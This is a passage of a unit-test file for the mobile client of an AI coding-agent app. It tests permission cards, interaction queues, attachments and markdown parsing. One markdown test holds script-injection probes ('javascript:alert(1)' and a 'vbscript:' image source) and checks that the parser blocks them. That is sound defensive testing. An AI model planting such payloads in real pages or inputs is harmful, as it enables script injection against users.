      expect(projectSlashCommandsInText('/skill:git', [bad])).assertEqual('/skill:git');
    });

    it('localizesAutoReviewUnavailablePermissionCardsOnly', 0, () => {
      // metadata.autoReviewUnavailable 标记的 permission 卡是 Auto-review 故障降级；
      // 普通 permission、缺标记和其他 kind 都不得出现这句提示。
      const degraded: Record<string, Object> = {};
      degraded['kind'] = 'permission';
      degraded['toolName'] = 'Bash';
      const metadata: Record<string, Object> = {};
      metadata['autoReviewUnavailable'] = true;
      degraded['metadata'] = metadata;
      expect(permissionAutoReviewUnavailableNotice(degraded))
        .assertEqual('自动审批没完成，请确认要不要允许这次操作。');

      const ordinary: Record<string, Object> = {};
      ordinary['kind'] = 'permission';
      ordinary['toolName'] = 'Bash';
      expect(permissionAutoReviewUnavailableNotice(ordinary)).assertEqual('');

      // 非 true 的真值不算标记（对齐共享实现的 === true）。
      const looseMetadata: Record<string, Object> = {};
      looseMetadata['autoReviewUnavailable'] = 'yes';
      const loose: Record<string, Object> = {};
      loose['kind'] = 'permission';
      loose['metadata'] = looseMetadata;
      expect(permissionAutoReviewUnavailableNotice(loose)).assertEqual('');

      // Ask User 带同名标记也不显示：这句只解释权限确认卡的来路。
      const ask: Record<string, Object> = {};
      ask['kind'] = 'ask_user_question';
      ask['metadata'] = metadata;
      expect(permissionAutoReviewUnavailableNotice(ask)).assertEqual('');
    });

    it('usesSessionScopedPermissionSuggestionsAndDecisionSchema', 0, () => {      const sessionSuggestion: Record<string, Object> = {};
      sessionSuggestion['destination'] = 'session';
      sessionSuggestion['type'] = 'addRules';
      const userSuggestion: Record<string, Object> = {};
      userSuggestion['destination'] = 'user';
      const request: Record<string, Object> = {};
      request['toolName'] = 'Read';
      request['suggestions'] = [sessionSuggestion, userSuggestion];

      expect(sessionScopedPermissionSuggestions(request).length).assertEqual(1);
      expect(permissionCanAlwaysAllow(request)).assertEqual(true);
      const decision = buildPermissionDecision(request, 'always-allow');
      expect(decision['behavior']).assertEqual('allow');
      expect((decision['permissionUpdates'] as Object[]).length).assertEqual(1);
    });

    it('keepsInteractionPriorityAskDescriptionsAndPlanEvidence', 0, () => {
      const question: Record<string, Object> = {};
      const option: Record<string, Object> = {};
      option['label'] = '保守方案';
      option['description'] = '改动更小，风险更低';
      question['options'] = [option];
      const options = askOptionPresentations(question);
      expect(options.length).assertEqual(1);
      expect(options[0].description).assertEqual('改动更小，风险更低');

      const ask = new PendingInteraction();
      ask.requestId = 'ask';
      ask.kind = 'ask_user_question';
      const permission = new PendingInteraction();
      permission.requestId = 'permission';
      permission.kind = 'permission';
      const plan = new PendingInteraction();
      plan.requestId = 'plan';
      plan.kind = 'plan_review';
      const sorted = sortPendingInteractions([ask, permission, plan]);
      expect(sorted[0].requestId).assertEqual('plan');
      expect(sorted[1].requestId).assertEqual('permission');
      expect(sorted[2].requestId).assertEqual('ask');
      expect(interactionKindLabel('rename_sessions_confirm')).assertEqual('重命名');
      expect(interactionKindLabel('ghost_grant_confirm')).assertEqual('文件访问');
      expect(interactionPriority('rename_sessions_confirm')).assertEqual(3);
      expect(interactionPriority('ghost_grant_confirm')).assertEqual(3);

      const evidence = buildPlanReviewEvidence([
        '# 总览',
        '```md',
        '## 围栏内忽略',
        '```',
        '## 实现',
        '### 验证',
        '# 交付',
      ].join('\n'), '/repo/docs/plan.md', 3);
      expect(evidence.fileName).assertEqual('plan.md');
      expect(evidence.outlineTotalCount).assertEqual(4);
      expect(evidence.outlineItems.length).assertEqual(3);
      expect(evidence.outlineOverflowCount).assertEqual(1);
      expect(evidence.outlineItems[1].title).assertEqual('实现');
    });

    it('publishesAskDraftSelectionsAsClonedSnapshots', 0, () => {
      const store = new InteractionStore();
      let changed = 0;
      const unsubscribe = store.onChanged(() => {
        changed += 1;
      });
      const draft = new AskUserDraft();
      draft.selectedLabels = ['最近优先'];
      draft.answers.set('请选择排序方式', '最近优先');
      store.saveAskDraft('ask-1', draft);

      expect(changed).assertEqual(1);
      const snapshot = store.readAskDraft('ask-1');
      expect(snapshot !== null).assertEqual(true);
      expect(snapshot?.selectedLabels[0]).assertEqual('最近优先');
      snapshot?.selectedLabels.push('字母排序');
      expect(store.readAskDraft('ask-1')?.selectedLabels.length).assertEqual(1);
      unsubscribe();
    });

    it('keepsPendingInteractionsScopedToTheirSourceDevice', 0, () => {
      const store = new InteractionStore();
      const requestA: Record<string, Object> = {};
      requestA['requestId'] = 'same-request-a';
      requestA['kind'] = 'ask_user_question';
      const payloadA: Record<string, Object> = {};
      payloadA['sessionId'] = 'same-session';
      payloadA['request'] = requestA;
      store.handleInteractionRequest(payloadA, 'desktop-a');

      const requestB: Record<string, Object> = {};
      requestB['requestId'] = 'same-request-b';
      requestB['kind'] = 'permission';
      const payloadB: Record<string, Object> = {};
      payloadB['sessionId'] = 'same-session';
      payloadB['request'] = requestB;
      store.handleInteractionRequest(payloadB, 'desktop-b');

      expect(store.getPending('same-session', 'desktop-a').length).assertEqual(1);
      expect(store.getPending('same-session', 'desktop-a')[0].deviceId).assertEqual('desktop-a');
      expect(store.getPending('same-session', 'desktop-b').length).assertEqual(1);
      expect(store.getPending('same-session').length).assertEqual(0);

      const dismissed: Record<string, Object> = {};
      dismissed['sessionId'] = 'same-session';
      dismissed['requestId'] = 'same-request-a';
      store.handleInteractionDismissed(dismissed, 'desktop-a');
      expect(store.getPending('same-session', 'desktop-a').length).assertEqual(0);
      expect(store.getPending('same-session', 'desktop-b').length).assertEqual(1);
    });

    it('blocksComposerOnlyForLocallyResolvablePendingInteractions', 0, () => {
      const plugin = new PendingInteraction();
      plugin.requestId = 'plugin';
      plugin.kind = 'plugin_setup';
      const issue = new PendingInteraction();
      issue.requestId = 'issue';
      issue.kind = 'issue_confirm';
      const unknown = new PendingInteraction();
      unknown.requestId = 'unknown';
      unknown.kind = 'future_kind';
      const permission = new PendingInteraction();
      permission.requestId = 'permission';
      permission.kind = 'permission';
      const ask = new PendingInteraction();
      ask.requestId = 'ask';
      ask.kind = 'ask_user_question';
      const plan = new PendingInteraction();
      plan.requestId = 'plan';
      plan.kind = 'plan_review';

      expect(pendingInteractionsBlockRemoteComposer([])).assertEqual(false);
      expect(pendingInteractionsBlockRemoteComposer([plugin, issue, unknown])).assertEqual(false);
      expect(pendingInteractionsBlockRemoteComposer([plugin, permission])).assertEqual(true);
      expect(pendingInteractionsBlockRemoteComposer([ask])).assertEqual(true);
      expect(pendingInteractionsBlockRemoteComposer([plan])).assertEqual(true);
    });

    it('classifiesAttachmentRetriesAndKeepsTranscodedMetadataConsistent', 0, () => {
      expect(isRetryablePresignStatus(408)).assertEqual(true);
      expect(isRetryablePresignStatus(429)).assertEqual(true);
      expect(isRetryablePresignStatus(503)).assertEqual(true);
      expect(isRetryablePresignStatus(400)).assertEqual(false);
      expect(isRetryablePresignStatus(404)).assertEqual(false);

      const pngName = renameForImagePreprocess('camera.webp', 'png');
      expect(pngName).assertEqual('camera.png');
      expect(uploadExtForName(pngName)).assertEqual('png');
      expect(renameForImagePreprocess('capture', 'jpeg')).assertEqual('capture.jpg');

      expect(isUploadRevisionCurrent(2, 2, false, true)).assertEqual(true);
      expect(isUploadRevisionCurrent(3, 2, false, true)).assertEqual(false);
      expect(isUploadRevisionCurrent(2, 2, true, true)).assertEqual(false);
      expect(isUploadRevisionCurrent(2, 2, false, false)).assertEqual(false);

      const uploadingKey = composerAttachmentRenderKey('photo://1', 'uploading', 1);
      expect(composerAttachmentRenderKey('photo://1', 'ready', 1) === uploadingKey).assertEqual(false);
      expect(composerAttachmentRenderKey('photo://1', 'failed', 1) === uploadingKey).assertEqual(false);
      expect(composerAttachmentRenderKey('photo://1', 'uploading', 2) === uploadingKey).assertEqual(false);

      const firstLocalId = createComposerAttachmentLocalId();
      const secondLocalId = createComposerAttachmentLocalId();
      expect(firstLocalId.length > 0).assertEqual(true);
      expect(secondLocalId === firstLocalId).assertEqual(false);
      expect(composerAttachmentRenderKey(secondLocalId, 'ready', 1) ===
        composerAttachmentRenderKey(firstLocalId, 'ready', 1)).assertEqual(false);
    });

    it('recognizesSchedulerAutomationOrigin', 0, () => {
      const origin: Record<string, Object> = {};
      origin['kind'] = 'scheduler';
      origin['scheduleId'] = 'schedule-1';
      const agentMeta: Record<string, Object> = {};
      agentMeta['origin'] = origin;
      const raw: Record<string, Object> = {};
      raw['id'] = 'message-1';
      raw['role'] = 'user';
      raw['content'] = 'scheduled prompt';
      raw['agentMeta'] = agentMeta;

      expect(parseMessage(raw).automationOrigin).assertEqual(true);
    });

    it('rejectsIncompleteAutomationOrigin', 0, () => {
      const origin: Record<string, Object> = {};
      origin['kind'] = 'scheduler';
      const agentMeta: Record<string, Object> = {};
      agentMeta['origin'] = origin;
      const raw: Record<string, Object> = {};
      raw['id'] = 'message-2';
      raw['role'] = 'user';
      raw['content'] = 'not a valid scheduler message';
      raw['agentMeta'] = agentMeta;

      expect(parseMessage(raw).automationOrigin).assertEqual(false);
    });

    it('keepsSentTextAndImagesInAgentAndTranscriptShapes', 0, () => {
      const image = new RemoteImageRef();
      image.url = 'cindy-oss-attach://m/test';
      image.originalName = 'screen.png';
      image.mimeType = 'image/png';
      image.size = 42;
      image.sha256 = 'abc';

      const agentContent = buildAgentUserContent('请检查截图', [image]) as Object[];
      const imageBlock = agentContent[1] as Record<string, Object>;
      expect(agentContent.length).assertEqual(2);
      expect(imageBlock['type']).assertEqual('image');
      expect(imageBlock['path']).assertEqual(image.url);

      const persisted = JSON.parse(buildPersistedUserContent('请检查截图', [image])) as Record<string, Object>;
      expect(persisted['text']).assertEqual('请检查截图');
      const persistedImages = persisted['images'] as Object[];
      const persistedImage = persistedImages[0] as Record<string, Object>;
      expect(persistedImage['url']).assertEqual(image.url);
      expect(persistedImage['originalName']).assertEqual('screen.png');
    });

    it('usesMobileLongMessageThresholdsAndLineLimits', 0, () => {
      // Unit / production collapse estimator. This closes the CJK wrapping boundary
      // not covered by explicit newlines: 238 characters fit 14 estimated visual rows, 239 do not.
      expect(shouldAutoCollapseUserMessage('文'.repeat(238), false)).assertEqual(false);
      expect(shouldAutoCollapseUserMessage('文'.repeat(239), false)).assertEqual(true);
      const fiveLines = 'one\ntwo\nthree\nfour\nfive';
      expect(shouldAutoCollapseUserMessage(fiveLines, true)).assertEqual(true);
      expect(shouldAutoCollapseUserMessage(fiveLines, false)).assertEqual(false);
      expect(collapsedUserMessageLineLimit(true)).assertEqual(3);
      expect(collapsedUserMessageLineLimit(false)).assertEqual(10);
    });

    it('distinguishesSettledToolErrorsFromNormalOutput', 0, () => {
      const failed = new RemoteMessage();
      failed.role = 'tool_result';
      const failedContent: Record<string, Object> = {};
      failedContent['isError'] = true;
      failedContent['text'] = 'request failed';
      failed.content = failedContent;

      const plainFailure = new RemoteMessage();
      plainFailure.role = 'tool_result';
      plainFailure.content = 'Error: connection refused';

      const normal = new RemoteMessage();
      normal.role = 'tool_result';
      normal.content = 'Read docs/error-handling.md successfully';

      expect(toolResultHasError(failed)).assertEqual(true);
      expect(toolResultHasError(plainFailure, 'Bash')).assertEqual(true);
      expect(toolResultHasError(normal)).assertEqual(false);
    });

    // Unit, #15679: quoting a failure in a successful command result must not paint the step red.
    it('uses_explicit_failure_signals_in_work_results', 0, () => {
      const result = new RemoteMessage();
      result.role = 'tool_result';
      result.content = 'Verified failure handling: exit code 1 and permission denied are documented.';
      expect(toolResultHasError(result, 'Bash')).assertFalse();
      result.content = 'Execution ended\nExit code: 2';
      expect(toolResultHasError(result, 'Bash')).assertTrue();
      expect(toolResultHasError(result, 'Read')).assertFalse();
      result.content = '{"success":false,"message":"No results"}';
      expect(toolResultHasError(result, 'Read')).assertTrue();
    });

    it('keepsContentToolErrorsAnchoredAndPreservesFullToolResults', 0, () => {
      const contentMention = new RemoteMessage();
      contentMention.role = 'tool_result';
      contentMention.content = 'docs/error-handling.md\nThis document explains failure recovery.';
      expect(toolResultHasError(contentMention, 'Read')).assertEqual(false);

      const contentFailure = new RemoteMessage();
      contentFailure.role = 'tool_result';
      contentFailure.content = 'Error: ENOENT /repo/missing.txt';
      expect(toolResultHasError(contentFailure, 'Read')).assertEqual(true);

      expect(shouldSplitToolGroup(
        '2026-08-09T00:00:00.000Z', '2026-08-09T00:31:00.000Z')).assertEqual(true);
      expect(shouldSplitToolGroup(
        '2026-08-09T00:00:00.000Z', '2026-08-09T00:29:00.000Z')).assertEqual(false);
    });

    it('parsesSafeMarkdownImagesAndLeavesScriptSchemesAsText', 0, () => {
      const tokens = tokenizeInline('before ![chart](xdt-image://art/chart.png) <img src="cindy-media://blobs/photo.png" alt="photo"> after');
      let imageCount = 0;
      for (let i = 0; i < tokens.length; i++) {
        if (tokens[i].kind === 'image') imageCount += 1;
      }
      expect(imageCount).assertEqual(2);

      const blocked = tokenizeInline('![bad](javascript:alert(1)) and <img src="vbscript:evil">');
      let blockedImageCount = 0;
      for (let i = 0; i < blocked.length; i++) {
        if (blocked[i].kind === 'image') blockedImageCount += 1;
      }
      expect(blockedImageCount).assertEqual(0);
    });

    it('keepsBalancedParenthesesInMarkdownLinkAndImageDestinations', 0, () => {
      const tokens = tokenizeInline('见 [Python](https://en.wikipedia.org/wiki/Python_(programming_language)) 词条，'
        + '另见 [Foo](https://example.com/a_(b)/c_(d)). ![图](https://example.com/shot_(1).png) [普通](https://example.com/a) (完)');
      const targets: string[] = [];
      for (const token of tokens) {
        if (token.kind === 'link' || token.kind === 'image') targets.push(token.kind + '=' + token.value + '=' + token.url);
      }
      expect(targets.join('|')).assertEqual('link=Python=https://en.wikipedia.org/wiki/Python_(programming_language)'
        + '|link=Foo=https://example.com/a_(b)/c_(d)|image=图=https://example.com/shot_(1).png|link=普通=https://example.com/a');
      expect(tokens[2].value).assertEqual(' 词条，另见 ');
      expect(tokens[4].value).assertEqual('. ');
      expect(tokens[tokens.length - 1].value).assertEqual(' (完)');
    });

    it('preservesMarkdownFormattingAroundImagesAndTaskLists', 0, () => {
      const tokens = tokenizeInline(
        '**bold** *em* ~~gone~~ $x^2$ ![chart](xdt-image://art/chart.png) `code`');
      expect(tokens[0].kind).assertEqual('strong');
      expect(tokens[2].kind).assertEqual('emphasis');
      expect(tokens[4].kind).assertEqual('strikethrough');
      expect(tokens[6].kind).assertEqual('math');
      expect(tokens[8].kind).assertEqual('image');
      expect(tokens[10].kind).assertEqual('code');
      const groups = groupInlineTokens(tokens);
      expect(groups.length).assertEqual(3);
      expect(groups[0].tokens[0].kind).assertEqual('strong');
      expect(groups[1].image?.kind).assertEqual('image');
      expect(groups[2].tokens[0].kind).assertEqual('text');

      const blocks = parseMarkdown('## **计划** ##\n\n- [x] 已完成\n- [ ] 待处理');
      expect(blocks[0].type).assertEqual('heading');
      expect(blocks[0].text).assertEqual('**计划**');
      expect(blocks[0].inlineTokens[0].kind).assertEqual('strong');
      expect(blocks[1].itemChecked[0]).assertEqual(1);
      expect(blocks[1].itemChecked[1]).assertEqual(0);

      const currency = tokenizeInline('$5 和 $10；`$HOME`');
      let mathCount = 0;
      for (let i = 0; i < currency.length; i++) {
        if (currency[i].kind === 'math') mathCount += 1;
      }
      expect(mathCount).assertEqual(0);
    });

    it('groupsBoundedSelectableMarkdownTextRunsAroundComplexBlocks', 0, () => {
      const blocks = parseMarkdown(
        '# 标题\n\n第一段\n\n- 第一项\n- 第二项\n\n```ts\nconst ready = true;\n```\n\n最后一段');
      const groups = groupMarkdownSelectableBlocks(blocks);
      expect(groups.length).assertEqual(3);
      expect(groups[0].type).assertEqual('text_run');
      expect(groups[0].textBlocks.length).assertEqual(4);
      expect(groups[0].textBlocks[0].type).assertEqual('heading');
      expect(groups[0].textBlocks[2].type).assertEqual('list_item');
      expect(groups[0].textBlocks[3].marker).assertEqual('-');
      expect(groups[1].type).assertEqual('single');
      expect(groups[1].block?.type).assertEqual('code');
      expect(groups[2].type).assertEqual('text_run');
      expect(groups[2].textBlocks[0].inlineTokens[0].value).assertEqual('最后一段');
    });

    it('splitsSelectableMarkdownRunsByBlockAndTextLimits', 0, () => {
      const blocks = parseMarkdown('一二三\n\n四五六\n\n七八九');
      const byBlocks = groupMarkdownSelectableBlocks(blocks, 2, 1800);
      expect(byBlocks.length).assertEqual(2);
      expect(byBlocks[0].textBlocks.length).assertEqual(2);
      expect(byBlocks[1].textBlocks.length).assertEqual(1);

      const byLength = groupMarkdownSelectableBlocks(blocks, 12, 7);
      expect(byLength.length).assertEqual(3);
      expect(byLength[0].textBlocks.length).assertEqual(1);
      expect(byLength[1].textBlocks.length).assertEqual(1);
      expect(byLength[2].textBlocks.length).assertEqual(1);
    });

    it('keepsMarkdownImagesOutsideSelectableTextRuns', 0, () => {
      const blocks = parseMarkdown('前文\n\n图片 ![图](https://example.com/a.png) 后文\n\n尾文');
      const groups = groupMarkdownSelectableBlocks(blocks);
      expect(groups.length).assertEqual(3);
      expect(groups[0].type).assertEqual('text_run');
      expect(groups[1].type).assertEqual('single');
      expect(groups[1].block?.type).assertEqual('paragraph');
      expect(groups[2].type).assertEqual('text_run');
    });

    it('endsTableAtHeadingQuoteOrListWithPipes', 0, () => {
      const headingAfter = parseMarkdown('| a | b |\n|---|---|\n| 1 | 2 |\n## heading | with pipe');
      expect(headingAfter[0].type).assertEqual('table');
      expect(headingAfter[0].rows.length).assertEqual(1);
      expect(headingAfter[1].type).assertEqual('heading');
      expect(headingAfter[1].text).assertEqual('heading | with pipe');

      const quoteAfter = parseMarkdown('| a | b |\n|---|---|\n| 1 | 2 |\n> quote | with pipe');
      expect(quoteAfter[0].type).assertEqual('table');
      expect(quoteAfter[0].rows.length).assertEqual(1);
      expect(quoteAfter[1].type).assertEqual('quote');

      const unorderedAfter = parseMarkdown('| a | b |\n|---|---|\n| 1 | 2 |\n- item | with pipe');
      expect(unorderedAfter[0].type).assertEqual('table');
      expect(unorderedAfter[0].rows.length).assertEqual(1);
      expect(unorderedAfter[1].type).assertEqual('list');

      const orderedDotAfter = parseMarkdown('| a | b |\n|---|---|\n| 1 | 2 |\n1. item | with pipe');
      expect(orderedDotAfter[0].type).assertEqual('table');
      expect(orderedDotAfter[0].rows.length).assertEqual(1);
      expect(orderedDotAfter[1].type).assertEqual('list');
      expect(orderedDotAfter[1].ordered).assertEqual(true);

      const orderedParenAfter = parseMarkdown('| a | b |\n|---|---|\n| 1 | 2 |\n1) item | with pipe');
      expect(orderedParenAfter[0].type).assertEqual('table');
      expect(orderedParenAfter[0].rows.length).assertEqual(1);
      expect(orderedParenAfter[1].type).assertEqual('list');
      expect(orderedParenAfter[1].ordered).assertEqual(true);

      const normalRows = parseMarkdown('| a | b |\n|---|---|\n| 1 | 2 |\n| 3 | 4 |');
      expect(normalRows[0].type).assertEqual('table');
      expect(normalRows[0].rows.length).assertEqual(2);

      const headingNotTable = parseMarkdown('| a | b |\n|---|---|\n| 1 | 2 |\n## A | B\n---\nbody');
      expect(headingNotTable[0].type).assertEqual('table');
      expect(headingNotTable[0].rows.length).assertEqual(1);
      expect(headingNotTable[1].type).assertEqual('heading');
      expect(headingNotTable[1].text).assertEqual('A | B');
      expect(headingNotTable[2].type).assertEqual('divider');
      expect(headingNotTable[3].type).assertEqual('paragraph');
    });

    it('reusesStableMarkdownBlocksWhileStreamingTailGrows', 0, () => {
      const message = new RemoteMessage();
      message.id = 'streaming-markdown-block-reuse';
      message.clientId = message.id;
      message.sessionId = 'streaming-markdown-session';
      message.role = 'assistant';
      message.content = '已经完成的第一段\n\n正在输出';
      message.isStreaming = true;

      const first = buildRenderItems([message], true)[0] as RenderMessageItem;
      const stableBlockSeq = first.mdBlocks[0].seq;
      const growingBlockSeq = first.mdBlocks[1].seq;

      message.content = '已经完成的第一段\n\n正在输出新内容';
      const second = buildRenderItems([message], true)[0] as RenderMessageItem;
      expect(second.mdBlocks[0].seq).assertEqual(stableBlockSeq);
      expect(second.mdBlocks[1].seq === growingBlockSeq).assertEqual(false);
      expect(second.mdBlocks[1].text).assertEqual('正在输出新内容');
    });

    it('parsesOnlyCompactThinkingStrongAndCodeMarkers', 0, () => {
      const tokens = tokenizeThinkingText('**Reviewing** `TaskPage.ets` and ``a ` b``');
      expect(tokens.length).assertEqual(5);
      expect(tokens[0].kind).assertEqual('strong');
      expect(tokens[0].value).assertEqual('Reviewing');
      expect(tokens[1].kind).assertEqual('text');
      expect(tokens[2].kind).assertEqual('code');
      expect(tokens[2].value).assertEqual('TaskPage.ets');
      expect(tokens[4].kind).assertEqual('code');
      expect(tokens[4].value).assertEqual('a ` b');

      const literal = tokenizeThinkingText('\\**escaped** **unclosed `also unclosed');
      expect(literal.length).assertEqual(1);
      expect(literal[0].kind).assertEqual('text');
      expect(literal[0].value).assertEqual('\\**escaped** **unclosed `also unclosed');

      const unsupported = tokenizeThinkingText('*emphasis* [link](https://example.com)');
      expect(unsupported.length).assertEqual(1);
      expect(unsupported[0].kind).assertEqual('text');
    });

    it('searchesNestedWorkAndPreservesTheSelectedHitAcrossPrepend', 0, () => {
      const thinking = new RenderThinkingItem();
      thinking.type = 'thinking';
      thinking.key = 'thinking-leaf';
      thinking.body = 'deep needle';
      const work = new RenderWorkGroupItem();
      work.type = 'work_group';
      work.key = 'work-inner';
      work.children = [thinking];
      const subagent = new RenderSubagentGroupItem();
      subagent.type = 'subagent_group';
      subagent.key = 'subagent-top';
      subagent.children = [work];

      const task = new RenderAgentTaskItem();
      task.type = 'agent_task';
      task.key = 'agent-task-top';
      task.update = new AgentTaskUpdate();
      task.update.taskId = 'task-source';
      task.update.description = 'second needle';

      const firstHits = findMessageSearchHits([subagent, task], 'needle');
      expect(firstHits.length).assertEqual(2);
      expect(firstHits[0].itemKey).assertEqual('subagent-top');
      expect(firstHits[0].sourceKey).assertEqual('thinking-leaf');
      expect(firstHits[1].sourceKey).assertEqual('task-source');

      const prepended = new RenderThinkingItem();
      prepended.type = 'thinking';
      prepended.key = 'older-source';
      prepended.body = 'older needle';
      const afterPrepend = findMessageSearchHits([prepended, subagent, task], 'needle');
      expect(reconcileMessageSearchIndex(
        afterPrepend, 1, firstHits[1].sourceKey)).assertEqual(2);
      expect(nextMessageSearchIndex(afterPrepend.length, 0, -1)).assertEqual(2);

      expect(messageSearchPagingPresentation('needle', true, false, 0).label)
        .assertEqual('加载更早继续搜索');
      expect(messageSearchPagingPresentation('needle', true, true, 1).enabled)
        .assertEqual(false);
    });

    it('tracksProjectionCapabilityAndAuthorityFences', 0, () => {
      expect(parseInputProjection(undefined, 's1').continuationInFlightProjectionCapability)
        .assertEqual('unknown');
      const legacy: Record<string, Object> = {};
      legacy['sessionId'] = 's1';
      expect(parseInputProjection(legacy, 's1').continuationInFlightProjectionCapability)
        .assertEqual('legacy');
      const supported: Record<string, Object> = {};
      supported['sessionId'] = 's1';
      supported['continuationTurnClientId'] = JSON.parse('null') as Object;
      expect(parseInputProjection(supported, 's1').continuationInFlightProjectionCapability)
        .assertEqual('supported');

      const store = new InputQueueStore();
      const beforePush = store.captureAuthorityEpoch('s1');
      const owner: Record<string, Object> = {};
      owner['sessionId'] = 's1';
      owner['continuationTurnClientId'] = 'continuation-1';
      store.handleProjectionPush(owner);
      expect(store.captureAuthorityEpoch('s1') > beforePush).assertEqual(true);
      store.noteTurnTerminal('s1');
      expect(store.getProjection('s1').continuationTurnClientId).assertEqual('');
      store.activateSession('device-1', 's1');
      const beforeClear = store.captureAuthorityEpoch('s1');
      store.clearSession('s1');
      expect(store.captureAuthorityEpoch('s1') > beforeClear).assertEqual(true);
      void store.resyncActiveSessions();
      expect(store.getProjection('s1').pendingQueue.length).assertEqual(0);
      const oldOther = store.captureAuthorityEpoch('other');
      store.clearAll();
      expect(store.captureAuthorityEpoch('other') > oldOther).assertEqual(true);

      const beforeStop = store.captureAuthorityEpoch('stop-session');
      store.stop('device-1', 'stop-session').catch(() => {});
      expect(store.captureAuthorityEpoch('stop-session') > beforeStop).assertEqual(true);
    });

    it('acceptsMobileCompatibleEmptyQueuedInputFields', 0, () => {
      const chat: Record<string, Object> = {};
      chat['role'] = 'user';
      chat['createdAt'] = '2026-08-01T00:00:00.000Z';
      const raw: Record<string, Object> = {};
      raw['clientId'] = 'empty-message';
      raw['text'] = '';
      raw['persistedContent'] = '';
      raw['model'] = '';
      raw['workingDir'] = '';
      const emptyCreateOpts: Record<string, Object> = {};
      raw['createOpts'] = emptyCreateOpts;
      raw['chatMessage'] = chat;
      expect(parseQueuedInputItem(raw) !== null).assertEqual(true);
    });

    it('invalidatesProjectionWhenOwningDeviceBecomesUnavailable', 0, () => {
      const store = new InputQueueStore();
      const session = new RemoteSession();
      session.id = 'owned-session';
      session.model = 'model';
      session.permissionMode = 'ask';
      store.seedOptimisticText('device-1', session, 'hello', [], 'stable-client');
      const before = store.captureAuthorityEpoch(session.id);
      expect(store.getProjection(session.id).pendingQueue.length).assertEqual(1);
      store.invalidateDevice('device-1');
      expect(store.getProjection(session.id).pendingQueue.length).assertEqual(0);
      const lateProjection: Record<string, Object> = {};
      lateProjection['sessionId'] = session.id;
      lateProjection['pendingQueue'] = [];
      store.handleProjectionPush(lateProjection, 'device-1');
      expect(store.getProjection(session.id, 'device-1').pendingQueue.length).assertEqual(0);
      expect(store.captureAuthorityEpoch(session.id) > before).assertEqual(true);
    });

    it('rejectsForeignInputProjectionAndTerminalForSameSession', 0, () => {
      const store = new InputQueueStore();
      const session = new RemoteSession();
      session.id = 'same-session-queue';
      session.model = 'model';
      session.permissionMode = 'ask';
      store.seedOptimisticText('desktop-a', session, 'from A', [], 'queue-a');

      const ownerProjection: Record<string, Object> = {};
      ownerProjection['sessionId'] = session.id;
      ownerProjection['continuationTurnClientId'] = 'continuation-a';
      ownerProjection['pendingQueue'] = [
        store.getProjection(session.id, 'desktop-a').pendingQueue[0].raw,
      ];
      store.handleProjectionPush(ownerProjection, 'desktop-a');

      const foreignProjection: Record<string, Object> = {};
      foreignProjection['sessionId'] = session.id;
      foreignProjection['continuationTurnClientId'] = '';
      foreignProjection['pendingQueue'] = [];
      store.handleProjectionPush(foreignProjection, 'desktop-b');
      store.noteTurnTerminal(session.id, 'desktop-b');

      const owner = store.getProjection(session.id, 'desktop-a');
      expect(owner.pendingQueue.length).assertEqual(1);
      expect(owner.continuationTurnClientId).assertEqual('continuation-a');
      expect(store.getProjection(session.id, 'desktop-b').pendingQueue.length).assertEqual(0);

      // 页面明确切换到 B 时清掉 A 的投影；之后 B 才能建立自己的队列上下文。
      store.seedOptimisticText('desktop-b', session, 'from B', [], 'queue-b');
      expect(store.getProjection(session.id, 'desktop-a').pendingQueue.length).assertEqual(0);
      expect(store.getProjection(session.id, 'desktop-b').pendingQueue.length).assertEqual(1);
    });

    it('doesNotDuplicateOptimisticFirstMessageWithStableClientId', 0, () => {
      const store = new InputQueueStore();
      const session = new RemoteSession();
      session.id = 'optimistic-session';
      session.model = 'model';
      session.permissionMode = 'ask';
      store.seedOptimisticText('device-1', session, 'first', [], 'stable-client');
      store.seedOptimisticText('device-1', session, 'first', [], 'stable-client');
      const queue = store.getProjection(session.id).pendingQueue;
      expect(queue.length).assertEqual(1);
      expect(queue[0].clientId).assertEqual('stable-client');
    });

    it('shows_forwarded_queue_and_settling_text_without_changing_the_wire_body', 0, () => {
      const store = new InputQueueStore();
      const session = new RemoteSession();
      session.id = 'forwarded-queue';
      session.model = 'model';
      const raw = '[来源] 任务 A\n用户原话："第一行\\n第二行"\nAgent补充："请处理"';
      store.seedOptimisticText('device-1', session, 'agent-only text', [], 'forwarded');
      store.seedOptimisticText('device-1', session, raw, [], 'ordinary');
      const items = store.getProjection(session.id, 'device-1').pendingQueue;
      const origin: Record<string, Object> = {};
      origin['kind'] = 'session';
      items[0].raw['origin'] = origin;
      items[0].raw['persistedContent'] = raw;
      const projection: Record<string, Object> = {};
      projection['sessionId'] = session.id;
      projection['pendingQueue'] = items.map((item) => item.raw as Object);
      store.handleProjectionPush(projection, 'device-1');
      const expected = '[来源] 任务 A\n\n用户原话：\n\n第一行\n第二行\n\nAgent补充：\n\n请处理';
      expect(store.getBubbles(session.id, 'device-1')[0].text).assertEqual(expected);
      expect(store.getBubbles(session.id, 'device-1')[1].text).assertEqual(raw);
      expect(store.getProjection(session.id, 'device-1').pendingQueue[0].text).assertEqual('agent-only text');
      expect(store.getProjection(session.id, 'device-1').pendingQueue[0].persistedContent).assertEqual(raw);
      projection['pendingQueue'] = [items[1].raw as Object];
      store.handleProjectionPush(projection, 'device-1');
      expect(store.getBubbles(session.id, 'device-1')[0].text).assertEqual(expected);

      const attachmentStore = new InputQueueStore();
      attachmentStore.seedOptimisticText('device-1', session, 'agent-only text', [], 'with-file');
      const attachmentItem = attachmentStore.getProjection(session.id, 'device-1').pendingQueue[0].raw;
      attachmentItem['origin'] = origin;
      const file: Record<string, Object> = {};
      file['path'] = 'attachment';
      attachmentItem['files'] = [file];
      const envelope: Record<string, Object> = {};
      envelope['text'] = raw;
      attachmentItem['persistedContent'] = JSON.stringify(envelope);
      const attachmentProjection: Record<string, Object> = {};
      attachmentProjection['sessionId'] = session.id;
      attachmentProjection['pendingQueue'] = [attachmentItem];
      attachmentStore.handleProjectionPush(attachmentProjection, 'device-1');
      expect(attachmentStore.getBubbles(session.id, 'device-1')[0].text).assertEqual(expected);
    });

    it('rebuildsQueueBubblePresentationAfterAckAndRenumbersAfterDrain', 0, () => {
      const store = new InputQueueStore();
      const session = new RemoteSession();
      session.id = 'queue-render-session';
      session.model = 'model';
      session.permissionMode = 'ask';
      store.seedOptimisticText('device-1', session, 'one', [], 'queue-1');
      store.seedOptimisticText('device-1', session, 'two', [], 'queue-2');
      store.seedOptimisticText('device-1', session, 'three', [], 'queue-3');
      const rawQueue = store.getProjection(session.id).pendingQueue
        .map((item) => item.raw as Object);

      const sendingProjection: Record<string, Object> = {};
